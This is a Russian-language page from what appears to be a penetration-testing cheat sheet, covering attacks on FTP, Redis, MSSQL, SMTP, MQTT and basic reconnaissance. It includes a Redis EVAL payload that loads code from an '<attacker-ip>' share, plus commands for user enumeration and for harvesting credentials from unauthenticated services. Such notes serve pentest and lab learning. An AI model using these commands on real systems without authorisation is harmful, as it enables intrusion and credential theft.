[← назад](README.md)

# Другие сервисы

## FTP
```bash
ftp ftp://<target>
# анонимный логин: anonymous / пустой пароль или любой email
```

## Redis (часто без аутентификации → RCE через `EVAL`/modules)
```bash
redis-cli -h <target>
# внутри, если доступна Lua eval и NFS/SMB share смонтирован:
EVAL "dofile('//<attacker-ip>/test')" 0
```

## MSSQL (через Impacket)
```bash
impacket-mssqlclient -windows-auth -debug <domain>/<user>:<password>@<target>
```
Если доступен `xp_cmdshell` — см.
[Foothold → msfvenom/shells](../05-foothold/README.md) и
[AD → lateral movement](../04-active-directory/lateral-movement.md).

## SMTP
```bash
telnet <target> 25
# внутри: HELO <что-угодно>, VRFY <user>, MAIL FROM/RCPT TO — проверка
# существования пользователей (VRFY/RCPT) и открытого релея
```

## MQTT (IoT / message broker)
```bash
mosquitto_sub -h <target> -t "#" -v    # подписка на ВСЕ топики (#) — часто
                                        # брокер без аутентификации отдаёт
                                        # все публикуемые сообщения открытым
                                        # текстом (креды, телеметрия и т.п.)
```

## WHOIS / базовая разведка по домену
```bash
whois <domain>
```
Полезно на самом первом шаге — регистратор, даты, иногда NS-серверы и
контакты.

## Метаданные файлов (exiftool)
```bash
exiftool <file>
```
Проверять EXIF/метаданные на скачанных с цели или с сайта файлах (фото,
документы) — там нередко остаются автор, путь на диске, GPS, версия ПО,
иногда даже креды/комментарии.

## Общий принцип
Любой безпарольный/слабопарольный сервис (Redis, SMB guest, anonymous FTP,
MSSQL со слабым `sa`/service-аккаунтом) — первая цель: оттуда либо читаются
конфиги с кредами, либо напрямую получается выполнение кода.
